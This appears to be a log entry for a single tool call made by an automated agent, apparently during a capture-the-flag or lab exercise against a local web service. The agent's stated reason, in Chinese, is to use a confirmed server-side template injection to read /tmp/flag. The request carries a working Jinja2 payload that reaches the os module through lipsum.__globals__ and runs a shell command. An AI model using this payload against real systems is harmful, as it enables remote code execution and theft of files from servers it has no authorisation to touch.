# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过已确认的 SSTI RCE 读取 /tmp/flag 内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"name":"{{lipsum.__globals__['os'].popen('cat /tmp/flag').read()}}"},"save-packet":true,"timeout":15,"url":"http://127.0.0.1:32984/greet"},"identifier":"read_tmp_flag"}
```

